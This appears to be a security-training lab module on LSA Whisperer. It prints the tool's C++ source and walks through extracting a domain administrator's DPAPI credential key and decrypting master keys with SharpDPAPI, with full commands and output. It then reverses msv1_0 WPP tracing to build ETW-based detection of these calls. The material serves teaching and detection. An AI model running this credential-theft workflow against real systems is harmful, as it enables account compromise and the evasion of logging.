        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-EMPWS</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>On the test VM, you can find the compiled sample program and tools at the following path:</u>

- **lsa-whisperer.exe**: `C:\Users\jake\Desktop\lsa-whisperer\Release\lsa-whisperer.exe`
- **SharpDpapi.exe**: `C:\Users\jake\Desktop\SharpDpapi.exe`
- **wpp_etl_parser.py**: `C:\Users\jake\Desktop\wpp_etl_parser.py`
- **RPCMon.exe**: `C:\Users\jake\Desktop\RPCMon_v1.2.0\RPCMon.exe`
- **msv1_0.dll.i64**: `C:\Users\Administrator\Desktop\Reversing\msv1_0.dll.i64`

---
## Lsa-Whisperer

The [LSA Whisperer project by `Evan McBroom` from SpecterOps](https://specterops.io/blog/2024/04/17/lsa-whisperer/?source=rss----f05f8696e3cc---4) is an additional tool that enables enumeration workflows and can trigger secret extraction without opening a process handle to `Lsass.exe`. It also supports extraction techniques that remain compatible with Credential Guard.

LSA Whisperer’s core capability is that it communicates with each authentication package using its private message protocol by routing custom request buffers through LSA, instead of interacting with `Lsass.exe` memory directly. This is explicitly the project’s focus: “interacting with authentication packages using their individual message protocols”, with package calls performed using `LsaCallAuthenticationPackage` semantics. This design allows the tool to avoid generating alerts related to opening an `lsass` handle (e.g., [Sysmon Event ID 10](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90010)).


The first critical step is establishing an LSA communication channel. The code first attempts an SSPI RPC path on supported systems, then falls back to the standard user-mode LSA path via `LsaConnectUntrusted()` if RPC is unavailable or fails.

```cpp
Lsa::Lsa(std::ostream& out, bool useRpc, const std::wstring& portName)
    : out(out), useBroker(useBroker) {
    auto version{ NtVersion() };
    preNt61 = version.first < 6 || (version.first == 6 && version.second == 0);
    // The SSPI RPC interface is only supported on Windows 7 and above
    this->useRpc = useRpc && !preNt61;
    if (this->useRpc) {
        this->sspi = std::make_unique<Sspi>(portName);
        this->connected = this->sspi->Connected();
    }
    // Use LSA APIs to connect if connecting via RPC failed or the host is older than Windows 7
    if (!this->connected) {
        this->useRpc = false;
        if (SUCCEEDED(LsaConnectUntrusted(&this->lsaHandle))) {
            connected = true;
        }
    }
}
```

Once connected, the main workflow is to resolve an authentication package ID and submit a raw request buffer to that package. This is done by calling `LsaLookupAuthenticationPackage()` (or the RPC equivalent) and then invoking the package using the resolved identifier, which forms the basic “package call” pattern.

```cpp
bool Lsa::CallPackage(const std::string& package, const std::string& submitBuffer, void** returnBuffer, size_t* returnBufferLength) const {
    bool result{ false };
    if (returnBuffer) {
        *returnBuffer = reinterpret_cast<void*>(0x0);
        LSA_STRING packageName;
        RtlInitString(reinterpret_cast<PSTRING>(&packageName), package.data());
        ULONG authPackage;
        NTSTATUS status;
        if (useRpc) {
            status = this->sspi->LsaLookupAuthenticationPackage(&packageName, &authPackage);
        } else {
            status = LsaLookupAuthenticationPackage(this->lsaHandle, &packageName, &authPackage);
        }
        if (SUCCEEDED(status)) {
            result = CallPackage(authPackage, submitBuffer, returnBuffer, returnBufferLength);
        } else {
            out << "Error: Could not find authentication package " << package << std::endl;
        }
    }
    return result;
}
```

For the `cloudap.dll` Authentication Package, a particularly important primitive is calling plugins via a generic request structure that embeds JSON. The tool builds a [CALL_PLUGIN_GENERIC_REQUEST](https://github.com/EvanMcBroom/lsa-whisperer/blob/f25eca1403e9704825068759d1c79c092a3c8214/include/cloudap.hpp#L37-L42), copies the plugin GUID, appends the JSON payload, and forwards the request to the `cloudap` package. It also logs both the input and output JSON, which is useful operationally and is also relevant from a detection perspective due to visible strings and structured payloads. This is implemented in [Proxy::CallPluginGeneric](https://github.com/EvanMcBroom/lsa-whisperer/blob/f25eca1403e9704825068759d1c79c092a3c8214/source/cloudap.cpp#L30) in [cloudap.cpp](https://github.com/EvanMcBroom/lsa-whisperer/blob/f25eca1403e9704825068759d1c79c092a3c8214/source/cloudap.cpp#L30).

```cpp
bool Proxy::CallPluginGeneric(const GUID* plugin, const std::string& json, void** returnBuffer, size_t* returnBufferLength) const {
        
        lsa->out << "InputJson: " << json << std::endl;
        
        size_t requestLength{ sizeof(CALL_PLUGIN_GENERIC_REQUEST) + json.size() + 1 };
        
        auto request{ reinterpret_cast<CALL_PLUGIN_GENERIC_REQUEST*>(std::malloc(requestLength)) };
        
        std::memset(request, 0, requestLength);
        request->MessageType = PROTOCOL_MESSAGE_TYPE::CallPluginGeneric;
        
        std::memcpy(&request->Package, plugin, sizeof(GUID));
        request->BufferLength = json.size() + 1;
        
        std::memcpy(request->Buffer, json.data(), json.length());
        request->Buffer[json.length()] = '\0';

        if (lsa->Connected()) {
            
            std::string stringSubmitBuffer(reinterpret_cast<const char*>(request), requestLength);
            *returnBufferLength = 0;
            
            auto result{ lsa->CallPackage(CLOUDAP_NAME_A, stringSubmitBuffer, returnBuffer, returnBufferLength) };
            
            if (*returnBufferLength) {
                std::string output{ reinterpret_cast<char*>(*returnBuffer), reinterpret_cast<char*>(*returnBuffer) + *returnBufferLength };
                lsa->out << "OutputJson: " << output << std::endl;
            }
            return result;
        }
        
        return false;
    }
```

A concrete example of this mechanism is the Entra ID (Azure AD) plugin path used to request SSO cookies. The request logic is implemented in [Proxy::CreateSSOCookie](https://github.com/EvanMcBroom/lsa-whisperer/blob/f25eca1403e9704825068759d1c79c092a3c8214/source/cloudap.cpp#L315), which builds a JSON object containing a call number, a URL payload that embeds `sso_nonce`, and a generated `correlationId`, and then forwards it through [CallPluginGeneric()](https://github.com/EvanMcBroom/lsa-whisperer/blob/f25eca1403e9704825068759d1c79c092a3c8214/source/cloudap.cpp#L320).

```cpp
bool Proxy::CreateSSOCookie(const std::string& server, const std::string& nonce) const {
    std::stringstream stream;
    stream << "{\"call\":2,\"payload\":\"https://" << server << "/?sso_nonce=" << nonce << "\", \"correlationId\":\"" << CorrelationId() << "\"}";
    void* returnBuffer{ nullptr };
    size_t returnBufferLength{ 0 };
    auto result = CallPluginGeneric(&AadGlobalIdProviderGuid, stream.str(), &returnBuffer, &returnBufferLength);
    if (result) {
        LsaFreeReturnBuffer(returnBuffer);
    }
    return result;
}
```

On the `msv1_0` side, one of the most sensitive operations is querying “Credential Keys” via `GetCredentialKey`.

As shown in the diagram below, the DPAPI Credential Key is derived from the user secret, specifically the OWF hash of the password. It acts as the seed for the next step: it is used as an HMAC key and combined with the user's SID as a salt and context to derive a per-user Master Encryption Key.

![](images/module-342-073.png)

As a result, the DPAPI Credential Key can be used to decrypt and recover the contents of DPAPI master key files.

To retrieve the Credential Key, `Proxy::GetCredentialKey` prepares a [GET_CREDENTIAL_KEY_REQUEST](https://github.com/EvanMcBroom/lsa-whisperer/blob/f25eca1403e9704825068759d1c79c092a3c8214/include/msv1_0.hpp#L179-L183) keyed by a logon session LUID, submits it to `msv1_0`, and then interprets the returned key material as a SHA OWF, an NT OWF, or a “secure” key used for DPAPI-related workflows.

```cpp
bool Proxy::GetCredentialKey(PLUID luid) const {
        GET_CREDENTIAL_KEY_REQUEST request;
        request.LogonSession.LowPart = luid->LowPart;
        request.LogonSession.HighPart = luid->HighPart;
        GET_CREDENTIAL_KEY_RESPONSE* response;
        auto result{ CallPackage(request, &response) };
        if (result) {
            std::string shaOwf(reinterpret_cast<const char*>(&response->ShaPassword), MSV1_0_SHA_PASSWORD_LENGTH);
            OutputHex(lsa->out, "Local CredKey (SHA OWF)  ", shaOwf);
            // If there is data past the length for the ShaOwf and the NtOwf, then the NtOwf offset will actually be the Dpapi key
            if (*reinterpret_cast<DWORD*>(&response->Key2[MSV1_0_OWF_PASSWORD_LENGTH])) {
                std::string dpapiKey(reinterpret_cast<const char*>(&response->Key2), MSV1_0_CREDENTIAL_KEY_LENGTH);
                if (shaOwf.size() == dpapiKey.size() && !std::memcmp(shaOwf.data(), dpapiKey.data(), dpapiKey.size())) {
                    std::cout << "Domain CredKey: Not calculated yet for logon session. Reported as SHA OWF." << std::endl;
                } else {
                    OutputHex(lsa->out, "Domain CredKey (\"Secure\")", dpapiKey);
                }
            } else {
                std::string ntOwf(reinterpret_cast<const char*>(&response->Key2), MSV1_0_OWF_PASSWORD_LENGTH);
                OutputHex(lsa->out, "Domain CredKey (NT OWF)  ", ntOwf);
            }
            LsaFreeReturnBuffer(response);
        }
        return result;
    }
```

`Proxy::AddExtraCredentials` shows a Kerberos package-call pattern by building a `KERB_ADD_CREDENTIALS_REQUEST` for a specific logon-session (LUID), packing the variable-length `UNICODE_STRING` fields (`DomainName`, `UserName`, `Password`) into one contiguous buffer immediately after the fixed-size request header, and submitting that serialized request to the Kerberos Authentication Package via `CallPackage`. This enables the caller to supply extra credentials that Kerberos can associate with that logon session for later authentication operations.

```cpp
bool Proxy::AddExtraCredentials(PLUID luid, const std::wstring& domainName, const std::wstring& userName, const std::wstring& password, ULONG flags) const {
    
    auto requestSize{ sizeof(KERB_ADD_CREDENTIALS_REQUEST) + ((domainName.length() + userName.length() + password.length() + 3) * sizeof(wchar_t)) };
    std::string requestBytes(requestSize, '\0');
    auto request{ reinterpret_cast<PKERB_ADD_CREDENTIALS_REQUEST>(requestBytes.data()) };
    request->MessageType = static_cast<KERB_PROTOCOL_MESSAGE_TYPE>(PROTOCOL_MESSAGE_TYPE::AddExtraCredentials);
    request->LogonId.LowPart = luid->LowPart;
    request->LogonId.HighPart = luid->HighPart;
    request->Flags = flags;

    auto ptrUstring{ reinterpret_cast<std::byte*>(request + 1) };
    std::memcpy(ptrUstring, domainName.data(), domainName.size() * sizeof(wchar_t));
    request->DomainName = WCharToUString(reinterpret_cast<wchar_t*>(ptrUstring));

    ptrUstring = ptrUstring + ((domainName.length() + 1) * sizeof(wchar_t));
    std::memcpy(ptrUstring, userName.data(), userName.size() * sizeof(wchar_t));
    request->UserName = WCharToUString(reinterpret_cast<wchar_t*>(ptrUstring));

    ptrUstring = ptrUstring + ((userName.length() + 1) * sizeof(wchar_t));
    std::memcpy(ptrUstring, password.data(), password.size() * sizeof(wchar_t));
    request->Password = WCharToUString(reinterpret_cast<wchar_t*>(ptrUstring));

    void* response{ nullptr };
    return CallPackage(requestBytes, reinterpret_cast<void**>(&response));
}
```

The CLI is designed to route user commands directly to these package-call entry points, either as one-shot commands or through a REPL. The dispatcher hashes the first token and calls the matching package handler, which ultimately triggers the request-buffer logic shown above.

```cpp
switch (Hash(argv[0])) {
    case Hash("cloudap"): Cloudap::Call(lsa, argv); break;
    case Hash("kerberos"): Kerberos::Call(lsa, argv); break;
    case Hash("msv1_0"): Msv1_0::Call(lsa, argv); break;
    // ...
    default: break;
}
```

The project also includes a very detailed [wiki](https://github.com/EvanMcBroom/lsa-whisperer/wiki) that explains the role of each function across the Authentication Packages implemented by the project. At the time this module was written, LSA Whisperer implemented the Authentication Packages listed in the table below.

| Dll | Common Name | SP | RPC ID | RPC Authn |
|---|---|---:|---:|---|
| `cloudap` | Cloud AP | OAuth 2.0 | 36 | CLOUD_AP |
| `kerberos` | Kerberos | Kerberos | 16 | GSS_KERBEROS |
| `livessp` | Live SSP | ? | 32 | LIVE_SSP |
| `msv1_0` | Microsoft Authentication Package v1.0 | NTLM | 10 | WINNT |
| `negoexts` | Negotiate Extender | NEGOEX | 30 | NEGO_EXTENDER |
| `lsasrv` | Negotiate | SPNEGO | 9 | GSS_NEGOTIATE |
| `pku2u` | Public Key User to User | PKU2U | 31 | NEGO_PKU2U |
| `schannel` | Secure Channel | SSL/TLS | 14 | GSS_SCHANNEL |
| `sfapm` | Secret Filter AP | ? | -1 | DEFAULT |
| `tspkg` | Terminal Services Package |  | 22 | ? |
| `wdigest` | Windows Digest | Digest Access | 21 | DIGEST |

However, it is important to understand that LSA Whisperer does not fully bypass **Credential Guard**. Credential Guard places limitations on RPC-based calls for certain procedures. The table below lists commands and functions that are directly or indirectly impacted by Credential Guard and therefore become restricted.

| **Package** | **Command** | **Effect** | **Purpose** |
|---|---|---|---|
| `kerberos` | `KerbChangePassword` | Indirectly affected | Handles Kerberos password change operations. |
| `kerberos` | `RetrieveEncodedTicket` | Cannot get real TGT session key | Retrieves a Kerberos ticket in an encoded/serialized form. |
| `kerberos` | `RetrieveTicket` | Cannot get real TGT session key | Requests/retrieves a Kerberos ticket (service ticket or TGT) from the Kerberos package/LSA. |
| `msv1_0` | `MspGetCredentialKey` | Prevented | Obtains key material derived from logon credentials for use by authentication/SSPI. |
| `msv1_0` | `MspLm20GetChallengeResponse` | Prevented | Computes LM/NTLM challenge-response values used during NTLM authentication. |
| `msv1_0` | `MspNtDeriveCredential` | Prevented | Derives NT credential material (keys/hashes) from credentials for downstream authentication operations. |

That said, some highly sensitive functions remain effective even with Credential Guard enabled, as long as you have `NT AUTHORITY\SYSTEM`, including the [GetStrongCredentialKey](https://github.com/EvanMcBroom/lsa-whisperer/wiki/msv1_0#getstrongcredentialkey) method in the `msv1_0` package, which can retrieve a user’s DPAPI Credential Key, as described earlier.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The <code>Microsoft-Windows-Crypto-DPAPI</code> ETW provider does not log calls to <code>GetStrongCredentialKey</code>, even when they succeed. This provider is only triggered when <code>CryptProtectData</code> and <code>CryptUnprotectData</code> are called.</p>
    </div>
</div>

The Credential Key can be extracted as follows by using `lsa-whisperer.exe`. In this example, `AGROCORP\Administrator` is authenticated on `ACADEMY-CATA-EMPWS` via RDP. The user’s LUID can be obtained from an elevated PowerShell session on `ACADEMY-CATA-EMPWS`:

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Reminder: <code>AGROCORP\John</code> has local administrator rights on <code>ACADEMY-CATA-EMPWS</code>.</p>
    </div>
</div>

```powershell
PS C:\Windows\system32> Get-CimInstance Win32_LoggedOnUser | ? { $_.Antecedent.Domain -eq 'AGROCORP' -and $_.Antecedent.Name -eq 'Administrator' } | select @{N='User';E={"$($_.Antecedent.Domain)\$($_.Antecedent.Name)"}},@{N='LUID';E={[UInt64]$_.Dependent.LogonId}},@{N='LUIDHex';E={"{0:X}" -f [UInt64]$_.Dependent.LogonId}} -Unique

User                       LUID LUIDHex
----                       ---- -------
AGROCORP\Administrator 80726569 4CFCA29
```

You can also perform the same lookup directly for the `jake` account. This LUID can then be used with `lsa-whisperer.exe` to extract the domain admin’s DPAPI Credential Key within the context of their logon session on `ACADEMY-CATA-EMPWS`.

```shell
C:\Users\jake\Desktop\lsa-whisperer\Release>whoami
nt authority\system

C:\Users\jake\Desktop\lsa-whisperer\Release>lsa-whisperer.exe

lsa> msv1_0 GetStrongCredentialKey --luid 0x4D16C4E
InputData[0x58]: 150000000000000000000000000000000000000000000000000000000000000000000000000000004e6cd1040000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
OutputData[0x44]: 1500000000000000000000000000000000000000280000000000000000000000000000000000000000000000e77d1c9d074c688a78ad3ac551059f2c0000000000000000
ProtocolStatus: 0x0

Domain CredKey (NT OWF/"Secure")[0x14]: e77d1c9d074c688a78ad3ac551059f2c00000000
```

You can recover the same DPAPI domain Credential Key using `GetCredentialKey`:

```shell
lsa> msv1_0 GetCredentialKey --luid 0x4D16C4E
InputData[0x1c]: 12000000118fd0040000000000000000000000000000000000000000
OutputData[0x44]: 1200000000000000000000000000000000000000280000003c7374127c9a60f9e5b28d3a343eb7ac972367b2e77d1c9d074c688a78ad3ac551059f2c0000000000000000
ProtocolStatus: 0x0

Local CredKey (SHA OWF)  [0x14]: 3c7374127c9a60f9e5b28d3a343eb7ac972367b2
Domain CredKey (NT OWF)  [0x10]: e77d1c9d074c688a78ad3ac551059f2c
```

This `CredKey` can then be used with `SharpDPAPI` to decrypt and recover the master key for `AGROCORP\Administrator` on `ACADEMY-CATA-EMPWS`.

```shell
C:\Users\jake\Desktop>SharpDPAPI.exe masterkeys /credkey:e77d1c9d074c688a78ad3ac551059f2c target:C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-4252745326-2731605998-2328455067-500\bd22d371-b8da-4155-95e3-fb80c43ceb30

  __                 _   _       _ ___
 (_  |_   _. ._ ._  | \ |_) /\  |_) |
 __) | | (_| |  |_) |_/ |  /--\ |  _|_

  v1.12.0


[*] Action: User DPAPI Masterkey File Triage

[*] Found MasterKey : C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-4252745326-2731605998-2328455067-500\bd22d371-b8da-4155-95e3-fb80c43ceb30
[*] Found MasterKey : C:\Users\jake\AppData\Roaming\Microsoft\Protect\S-1-5-21-4252745326-2731605998-2328455067-1002\6e7a8010-b9dc-4ddb-a495-9052b29c7ba7
[*] Found MasterKey : C:\Users\lab_adm\AppData\Roaming\Microsoft\Protect\S-1-5-21-2712802632-2324259492-1677155984-1001\89ce7c3f-fc1a-4400-a20b-d2282daa19a3
[*] Found MasterKey : C:\Users\lab_adm\AppData\Roaming\Microsoft\Protect\S-1-5-21-2712802632-2324259492-1677155984-1001\f73cb98c-04fa-4226-8c21-d3de0067ac71
[*] Found MasterKey : C:\Users\msmith\AppData\Roaming\Microsoft\Protect\S-1-5-21-4252745326-2731605998-2328455067-1108\20e1277c-30fe-46c2-9e93-e24a38d79e83

[*] Preferred master keys:

C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-4252745326-2731605998-2328455067-500:bd22d371-b8da-4155-95e3-fb80c43ceb30
C:\Users\jake\AppData\Roaming\Microsoft\Protect\S-1-5-21-4252745326-2731605998-2328455067-1002:6e7a8010-b9dc-4ddb-a495-9052b29c7ba7
C:\Users\lab_adm\AppData\Roaming\Microsoft\Protect\S-1-5-21-2712802632-2324259492-1677155984-1001:f73cb98c-04fa-4226-8c21-d3de0067ac71
C:\Users\msmith\AppData\Roaming\Microsoft\Protect\S-1-5-21-4252745326-2731605998-2328455067-1108:20e1277c-30fe-46c2-9e93-e24a38d79e83

[*] User master key cache:

{bd22d371-b8da-4155-95e3-fb80c43ceb30}:36EA0EC1D689C06F880B1C669EB66AC64AEBA21A

SharpDPAPI completed in 00:00:01.2571604
```

Here, `36EA0EC1D689C06F880B1C669EB66AC64AEBA21A` is the SHA-1 of the decrypted master key. This key can then be used to decrypt DPAPI-protected secrets that were encrypted in the security context of `AGROCORP\Administrator` on `ACADEMY-CATA-EMPWS`. You can use the `GUID:SHA1` pair for the master key with `SharpDPAPI.exe` to decrypt those secrets.

---
## Detection Opportunities

To detect `lsa-whisperer` activity, the instinctive approach is to monitor RPC/ALPC communications between processes and the various authentication packages and LSA components, such as `SspiSrv.dll`, `DpapiSrv.dll`, or `lsasrv.dll`.

However, with current tooling such as the ETW provider `Microsoft-Windows-RPC` or Zeek’s `DCE/RPC` module, it is difficult to reliably determine which function was actually invoked on the server side. From the server's perspective, with these tools alone, it is typically difficult to reliably attribute calls to a specific server-side method. In addition, these RPC interfaces can be used by legitimate processes, which can generate a significant number of false positives. Without knowing which RPC methods are being invoked, and with only the interface UUID to rely on, it becomes difficult to distinguish legitimate callers from those invoking sensitive methods (e.g., `GetCredentialKey` or `GetStrongCredentialKey`).

### Leveraging Windows Software Trace Preprocessor (WPP) via ETW for Tracing RPC Functions

The ideal approach is to rely on a telemetry source that can tell us exactly which authentication package routine was invoked.

On `ACADEMY-CATA-CREDACCESS1`, we open the authentication package `msv1_0.dll` in IDA and navigate to `MspGetStrongCredentialKey`. Inside this routine, there are multiple trace and logging sites that record whether key steps succeed or fail as execution progresses. In particular, near the end of the function, the success or failure state of `MspGetStrongCredentialKey` is logged through the undocumented internal helper `WPP_SF_sds`. Functions such as `NtlmTraceErrorWithStatusViaWpp` also end up calling `WPP_SF_sds` internally.

```cpp
__int64 __fastcall MspGetStrongCredentialKey(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        unsigned int a4,
        void **a5,
        _DWORD *a6,
        _DWORD *a7)
{

 // <SNIP>

 if ( LogonSessionData < 0 )
  {
    NtlmTraceErrorWithStatusViaWpp("MspGetActualCredential", 0x7Du, "NtlmFailure", LogonSessionData);
  }
  else if ( WPP_GLOBAL_Control != &WPP_GLOBAL_Control && (*((_BYTE *)WPP_GLOBAL_Control + 28) & 8) != 0 )
  {
    WPP_SF_sds(
      *((_QWORD *)WPP_GLOBAL_Control + 2),
      14,
      v10,
      (unsigned int)"MspGetActualCredential",
      125,
      (__int64)"NtlmSuccess");
  }
  // <SNIP>

 if ( LogonSessionData < 0 )
  {
    NlpFreeClientBuffer(&v41);
    NtlmTraceErrorWithStatusViaWpp("MspGetStrongCredentialKey", 0x3ECu, "NtlmFailure", LogonSessionData);
  }
  else if ( WPP_GLOBAL_Control != &WPP_GLOBAL_Control && (*((_BYTE *)WPP_GLOBAL_Control + 28) & 8) != 0 )
  {
    WPP_SF_sds(
      *((_QWORD *)WPP_GLOBAL_Control + 2),
      14,
      v10,
      (unsigned int)"MspGetStrongCredentialKey",
      236,
      (__int64)"NtlmSuccess");
  }
  return (unsigned int)LogonSessionData;
}
```

These calls are WPP-related (Windows Software Trace Preprocessor), which is a compile-time instrumentation system Microsoft introduced to make ETW tracing straightforward for low-level components. Developers write trace statements using WPP macros such as `DoTraceMessage`, and during the build, the WPP preprocessor generates helper code plus metadata so those macros become efficient runtime calls into ETW. This is why `WPP_SF_sds` appears repeatedly in the decompilation: it is one of the generated helpers. In this case, `WPP_SF_sds` ultimately calls `EtwTraceMessage`.

```cpp
__int64 __fastcall WPP_SF_sds(__int64 a1, unsigned __int16 a2, __int64 a3, const char *a4, char a5, const char *a6)
{
  
  // <SNIP>

    a4 = "NULL";
  return EtwTraceMessage(
           a1,
           43i64,
           &WPP_ef8fdcbc9ccc3b54d801057e33a52714_Traceguids,
           a2,
           a4,
           v10,
           &a5,
           4i64,
           v6,
           v9,
           0i64);
}
```

The provider GUID for that WPP trace source is `{ef8fdcbc-9ccc-3b54-d801-057e33a52714}`, as shown in IDA by inspecting `WPP_ef8fdcbc9ccc3b54d801057e33a52714_Traceguids`:

```text
.rdata:000000018006CFB8 WPP_ef8fdcbc9ccc3b54d801057e33a52714_Traceguids dd 0EF8FDCBCh           ; Data1
.rdata:000000018006CFB8                                         ; DATA XREF: WPP_SF_sds+83↑o
.rdata:000000018006CFB8                                         ; WPP_SF_sdsD+91↑o
.rdata:000000018006CFBC                 dw 9CCCh                ; Data2
.rdata:000000018006CFBE                 dw 3B54h                ; Data3
.rdata:000000018006CFC0                 db 0D8h, 1, 5, 7Eh, 33h, 0A5h, 27h, 14h; Data4
```

`WPP_ef8fdcbc9ccc3b54d801057e33a52714_Traceguids` is not the GUID of a manifest-based ETW provider. It is a WPP-generated internal symbol that holds the provider GUID used by classic ETW and WPP tracing. Providers of this kind are often not self-describing, meaning there is no XML manifest that tools can render nicely, and they may be registered dynamically only when the component initializes WPP tracing. As a result, `logman query providers` will not show it as a friendly provider, even while `msv1_0.dll` is loaded.

```shell
C:\Users\Administrator>logman query providers | findstr /i {ef8fdcbc-9ccc-3b54-d801-057e33a52714}
```

We can still try to start a tracing session on this GUID directly with `logman`:

```shell
C:\> logman start SecTrace -ets -o C:\Users\jake\Desktop\SecTrace.etl -p "{ef8fdcbc-9ccc-3b54-d801-057e33a52714}" 0xFFFFFFFF 5
```

Next, we attempt to trigger DPAPI Credential Key retrieval again using `lsa-whisperer.exe`.

```shell
C:\Users\jake\Desktop\lsa-whisperer\Release>lsa-whisperer.exe

lsa> msv1_0 GetStrongCredentialKey --luid 0x4D16C4E
InputData[0x58]: 150000000000000000000000000000000000000000000000000000000000000000000000000000004e6cd1040000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
OutputData[0x44]: 1500000000000000000000000000000000000000280000000000000000000000000000000000000000000000e77d1c9d074c688a78ad3ac551059f2c0000000000000000
ProtocolStatus: 0x0
```

However, no events are written to `C:\Temp\SecTrace.etl`. This indicates that we cannot start a usable tracing session on that WPP GUID by ourselves. Instead, we can look at the ETW providers related to MSV1_0 and NTLM:

```shell
C:\Users\jake>logman query providers | findstr /I ntlm

Microsoft-Windows-NTLM                   {AC43300D-5FCC-4800-8E99-1BD3F85F0320}
NTLM Security Protocol                   {C92CF544-91B3-4DC0-8E11-C580339A0BF8}
Security: NTLM Authentication            {5BBB6C18-AA45-49B1-A15F-085F7ED0AA90}
```

We then start a trace session using the `NTLM Security Protocol` provider, whose GUID is `{C92CF544-91B3-4DC0-8E11-C580339A0BF8}`:

```shell
C:\>logman start NtlmTestTrace -ets -o C:\Users\jake\Desktop\NtlmTestTrace.etl -p "{C92CF544-91B3-4DC0-8E11-C580339A0BF8}" 0xFFFFFFFF 5
The command completed successfully.
```

After that, we rerun `GetStrongCredentialKey` in LSA Whisperer to retrieve the DPAPI credential key for a target logon session. Repeating it several times helps populate the ETL:

```shell
lsa> msv1_0 GetStrongCredentialKey --luid 0x1B7E54
InputData[0x58]: 15000000000000000000000000000000000000000000000000000000000000000000000000000000547e1b000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
OutputData[0x44]: 1500000000000000000000000000000000000000280000000000000000000000000000000000000000000000b9a6737665182f4b96f3964af239aabe0000000000000000
ProtocolStatus: 0x0
```

We then stop the trace session:

```shell
C:\Users\jake\Desktop>logman stop NtlmTestTrace -ets
The command completed successfully.
```

We take `NtlmTestTrace.etl` and inspect its raw content using `strings` on PwnBox:

```shell
strings NtlmTestTrace.etl 

19041.1.amd64fre.vb_release.191206-1406
msv1_0.pdb
NtlmCredIsoInProc::CompareCredentials
NtlmSuccess
NtlmCredIsoInProc::IsGMSACred
NtlmSuccess
MspGetActualCredential
NtlmSuccess
MspGetStrongCredentialKey
NtlmSuccess
NtlmCredIsoInProc::CompareCredentials
NtlmSuccess
NtlmCredIsoInProc::IsGMSACred
NtlmSuccess
MspGetActualCredential
NtlmSuccess
MspGetStrongCredentialKey
NtlmSuccess
MspGetStrongCredentialKey
NtlmSuccess
"|{n
NtlmCredIsoInProc::CompareCredentials
NtlmSuccess
_}{n
NtlmCredIsoInProc::IsGMSACred
NtlmSuccess
MspGetActualCredential
NtlmSuccess
MspGetStrongCredentialKey
<SNIP>
```

This confirms that enabling tracing through the `NTLM Security Protocol` provider caused the WPP-related logging that flows through helpers such as `WPP_SF_sds` to become active.

So, why does the `NTLM Security Protocol` ETW provider enable these WPP events? The `NTLM Security Protocol` is not a manifest-backed provider. It does not ship an XML manifest, and it is not a modern self-describing ETW provider, which means its event metadata (names, templates, and message strings) is not distributed as an ETW manifest:

```shell
C:\> wevtutil gp "NTLM Security Protocol" /ge /gm /f:xml
Failed to open metadata for publisher NTLM Security Protocol.
The system cannot find the file specified.
```

Enabling `NTLM Security Protocol` turns on an ETW control-plane entry point for tracing. In many WPP-instrumented components, the `GUID` you enable with `logman` is not necessarily the same `GUID` that ends up tagging the event records written into the ETL. In other words, the `NTLM Security Protocol` `GUID` acts as the control handle that sets categories and verbosity, while the actual messages can be emitted under a different WPP-specific `GUID`. Starting collection with `logman` against `NTLM Security Protocol` therefore enables a classic ETW tracing path backed by WPP-style instrumentation, where the provider you enable primarily controls tracing configuration rather than being the direct event-stamping provider.

### WPP Events Extraction

The file produced by the `NTLM Security Protocol` provider naturally contains ETW events, but we do not know how those events are formatted. Using `xxd`, we can spot specific markers that match the way an ETW event is laid out. The image below shows how we can recognize some of the fields present in a record generated by an ETW provider using WPP.

![](images/module-342-074.png)

Without diving into every detail that makes up each record, the `wpp_etl_parser.py` script handles parsing the ETL data for us and returns, in a readable format, the information we care about, including which functions were executed within `msv1_0.dll`. Here, we can clearly see that the trace logged executions of `MspGetStrongCredentialKey` at multiple timestamps.

```shell
C:\Users\jake\Desktop>python wpp_etl_parser.py ./NtlmTestTrace.etl

<SNIP>

====================================================================================================
EVENTS (48 total)
====================================================================================================
  #             Timestamp (UTC)           Timestamp (Local)     PID     TID                         Provider GUID  Msg#  Function                                        Status        Result    OK
---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
  0  2026-04-26 19:04:48.762261  2026-04-26 12:04:48.762261     712    3628  ef8fdcbc-9ccc-3b54-d801-057e33a52714    14  NtlmCredIsoInProc::CompareCredentials       0x0000013F   NtlmSuccess   YES
  1  2026-04-26 19:04:48.762282  2026-04-26 12:04:48.762282     712    3628  ef8fdcbc-9ccc-3b54-d801-057e33a52714    14  NtlmCredIsoInProc::IsGMSACred               0x0000010D   NtlmSuccess   YES
  2  2026-04-26 19:04:48.762304  2026-04-26 12:04:48.762304     712    3628  ef8fdcbc-9ccc-3b54-d801-057e33a52714    14  MspGetActualCredential                      0x0000007D   NtlmSuccess   YES
  3  2026-04-26 19:04:48.762727  2026-04-26 12:04:48.762727     712    3628  ef8fdcbc-9ccc-3b54-d801-057e33a52714    14  MspGetStrongCredentialKey                   0x000003EC   NtlmSuccess   YES
  4  2026-04-26 19:04:51.231506  2026-04-26 12:04:51.231506     712    3628  ef8fdcbc-9ccc-3b54-d801-057e33a52714    14  NtlmCredIsoInProc::CompareCredentials       0x0000013F   NtlmSuccess   YES
  5  2026-04-26 19:04:51.231530  2026-04-26 12:04:51.231530     712    3628  ef8fdcbc-9ccc-3b54-d801-057e33a52714    14  NtlmCredIsoInProc::IsGMSACred               0x0000010D   NtlmSuccess   YES

  <SNIP>
```

![](images/module-342-076.png)

These events can then be correlated with the output of the `Microsoft-Windows-RPC` ETW provider by comparing event timestamps. This makes it possible to determine which process issued which RPC call, which method was invoked (whether exposed by `msv1_0.dll` or another Authentication Package), and which RPC interface GUID was used.

![](images/module-342-075.png)


# Skills Assessment - Part 1
---

<div class="card bg-light">
    <div class="card-body">
